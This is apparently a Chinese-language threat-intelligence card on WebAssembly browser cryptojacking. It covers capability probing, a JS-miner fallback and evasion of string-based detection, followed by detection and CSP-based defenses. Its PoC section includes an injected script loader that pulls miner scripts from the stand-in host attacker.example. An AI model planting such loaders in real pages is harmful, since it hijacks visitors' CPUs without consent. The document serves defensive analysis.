---
id: web-generic-wasm-browser-cryptojacking-js-probe-fallback
title: 浏览器 WebAssembly 挖矿（cryptojacking）：JS 探测 Wasm 支持后下发 .wasm 矿机、不支持回退 JS 矿工，编译型二进制绕过字符串检测
type: scenario
domain: web
path: web/generic
technique: wasm-cryptojacking-capability-probe-js-miner-fallback
tags:
- web
- wasm
- webassembly
- cryptojacking
- browser-mining
- javascript
- client-side
- detection-evasion
- drive-by
- malicious-script
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1416
  verified_at: '2026-12-20T08:58:15+08:00'
  notes: 已对照原文及4张图核对：图4挖矿分流流程（支持Wasm下载.wasm挖矿/不支持回退Coin Mining JS）与Emscripten命令均一致；原文为上篇概念介绍、无矿机代码与样本，PoC已明确标注为按流程图重构的非原文示意，未验证真实挖矿样本。
url: /docs/web/generic/web-generic-wasm-browser-cryptojacking-js-probe-fallback/
draft: false
kb_aliases:
- WebAssembly 浏览器挖矿
- Wasm 挖矿（cryptojacking）
- 网页矿工 Wasm 模块
- 浏览器挖矿能力探测回退
- web cryptojacking WebAssembly
---

## 一句话结论

被注入恶意脚本的网页先用 JavaScript 探测访客浏览器是否支持 WebAssembly，支持就下载由 C 挖矿算法编译出的 `.wasm` 矿机模块、以接近本机的效率占用访客 CPU 挖矿，不支持则回退加载纯 JS 挖矿脚本；由于 Wasm 是编译后的二进制格式，基于明文字符串的检测几乎全部失效，且挖矿负载让受害者通常感觉不到。

## 原理

- **动机：Wasm 的性能**。JavaScript 引擎存在装箱、JIT 两阶段编译与运行时类型假设检查、自动垃圾回收、灵活内存布局等固有开销；WebAssembly 是面向 C/C++ 等本机语言的统一编译目标（asm.js 演化而来），在浏览器沙箱内以接近本机的速度执行。挖矿是典型的 CPU 密集计算，攻击者把用 C 实现的加密货币挖矿算法编译为 WebAssembly，作为库由页面 JS 胶水代码加载并实例化，从而比纯 JS 矿工更高效地吃满访客 CPU 周期且更不易被用户察觉。
- **两路分流**（原文图 4）：访客访问加载了恶意 JS 的网站 → JS 检测浏览器是否支持 Wasm 文件格式 → 支持：下载 WASM 文件并在浏览器内运行 → 受害者 CPU 被用于挖矿；不支持：加载 Coin Mining JS 脚本 → 同样用受害者 CPU 挖矿。回退分支保证在老版本或受限浏览器上仍能变现。
- **检测规避**：Wasm 模块是编译型二进制文件，传统针对 JS 源码中矿池域名、挖矿库名、关键 API 等明文字符串的检测手段对 Wasm 模块基本失效；主流浏览器（Chrome、Firefox、Microsoft Edge 等）均已支持 Wasm，使 Wasm 矿机分支覆盖面很广。
- **不需要漏洞**：整条链只依赖正常 Web API（脚本加载、Wasm 编译/实例化）、不依赖浏览器 0day 或绕过同源策略，攻击面就是“被攻陷站点 / 恶意广告位注入的脚本”。

## 触发条件

- 访客访问被攻陷的网站或加载了恶意广告的页面，页面执行攻击者注入的 JavaScript。
- 浏览器支持 WebAssembly（当前 Chrome、Firefox、Microsoft Edge 等主流浏览器均支持）→ 走 `.wasm` 矿机分支；不支持 → 走 JS 矿工回退分支。
- 原文未限定具体浏览器版本；两个分支只要求页面能加载并执行外部/内联脚本。

## 利用步骤

原文只给出流程图（图 4）与 Emscripten 编译说明、未给矿机代码，按流程可重构为：

1. 把 C 实现的挖矿算法用 Emscripten 编译成 Wasm：原文示例命令 `emcc hello.c -s WASM=1 -o hello.html`（`-s WASM=1` 指定输出 Wasm；`-o` 生成承载页面与 JS 胶水代码，胶水代码负责编译/实例化 Wasm 模块并接入 Web 环境）。
2. 在目标站点注入恶意 JS（被攻陷页面、恶意广告等渠道）。
3. 恶意 JS 探测浏览器能力：检查是否支持 Wasm（原文表述为 "checks if user's browser supports WASM file format"，典型写法为 `typeof WebAssembly === "object"`）。
4. 支持 Wasm 分支：下载 `.wasm` 模块与胶水 JS，实例化后开始挖矿，受害者 CPU 被占用。
5. 不支持 Wasm 分支：加载纯 JS 挖矿脚本（原文图 4 标注为 "Coin Mining Java scripts"）作为回退，同样用 CPU 挖矿。
6. 挖矿收益归攻击者（原文未展开矿池协议与上报细节）。

## PoC

原文无 PoC（仅给出概念流程图与 Emscripten 编译 Hello World 示例）。按原文图 4 流程的最小示意（非原文代码）：

```html
<!-- 被注入到网页的恶意 JS -->
<script>
(function () {
  var s = document.createElement('script');
  if (typeof WebAssembly === 'object') {
    // 支持 Wasm：加载胶水 JS，由它下载/实例化 .wasm 矿机模块
    s.src = '//attacker.example/wasm-miner.js';
  } else {
    // 不支持 Wasm：回退到纯 JS 矿工
    s.src = '//attacker.example/js-miner.js';
  }
  document.head.appendChild(s);
})();
</script>
```

```c
// 矿机核心：C 实现挖矿算法，用 emcc miner.c -s WASM=1 -o miner.html 编译成 .wasm + 胶水 JS
```

## 变体与关联

- 回退分支变体：不被 Wasm 支持的环境回退到纯 JS/asm.js 矿工（原文图 4 的 "Coin Mining Java scripts"）。asm.js 是 Wasm 的前身、同为 C/C++ 编译目标，性能优于普通 JS，可作为中间回退层。
- 原文摘要还预告了 Wasm 恶意用途的其它方向，但本篇（上篇）未展开，仅作线索：用 Wasm 编写技术支持诈骗页面以提高检测难度、把 JS 编写的浏览器漏洞利用改写为 Wasm、基于 Wasm 的键盘记录器窃取表单输入。
- 关联手法：页面注入/第三方脚本投毒（waterhole）、恶意广告投递；端点侧对应“挖矿木马/挖矿应急响应”类取证场景。

## 检测与防御

- **检测**：因字符串检测对编译后的 Wasm 失效，应以行为与二进制特征为主——监控浏览器/端点持续高 CPU 占用与异常页面进程、可疑 `.wasm` 下载请求、到矿池域名/端口的连接；对下发到终端的 `.wasm` 做哈希与静态结构分析（import/export 名称、data 段常量、矿池 worker 名等）；结合代理日志对矿池域名做 IOC。
- **防御**：页面侧用 CSP 的 `script-src` 白名单限制脚本来源，阻断注入 JS 动态加载外部矿机；广告拦截/脚本拦截规则；不需要 Wasm 的高风险终端可通过浏览器扩展或企业策略禁用 WebAssembly；站点及时修补导致脚本注入的漏洞并下线废弃第三方脚本。
- **边界**：本篇为概念与流程图级别描述，未给出具体矿机代码、矿池或样本；卡片只覆盖“浏览器 Wasm 挖矿”这一条本篇已描述的链。
